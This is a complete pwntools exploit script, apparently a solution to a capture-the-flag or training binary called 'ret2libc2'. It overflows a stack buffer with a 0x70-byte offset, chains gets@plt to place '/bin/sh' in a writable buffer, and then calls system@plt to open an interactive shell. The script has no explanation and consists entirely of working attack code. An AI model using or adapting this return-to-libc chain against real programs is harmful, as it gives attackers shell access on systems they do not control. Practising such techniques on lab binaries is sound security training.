from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc2')
gets_plt = elf.plt['gets']
system_plt = elf.plt['system']
buf2 = elf.symbols['buf2']

pop_ebx = 0x0804843d
offset = 0x70

p = process('./ret2libc2')
payload = flat([
    b'A' * offset,
    gets_plt,
    pop_ebx,
    buf2,
    system_plt,
    0xdeadbeef,
    buf2,
])

p.sendline(payload)
p.sendline(b'/bin/sh')
p.interactive()
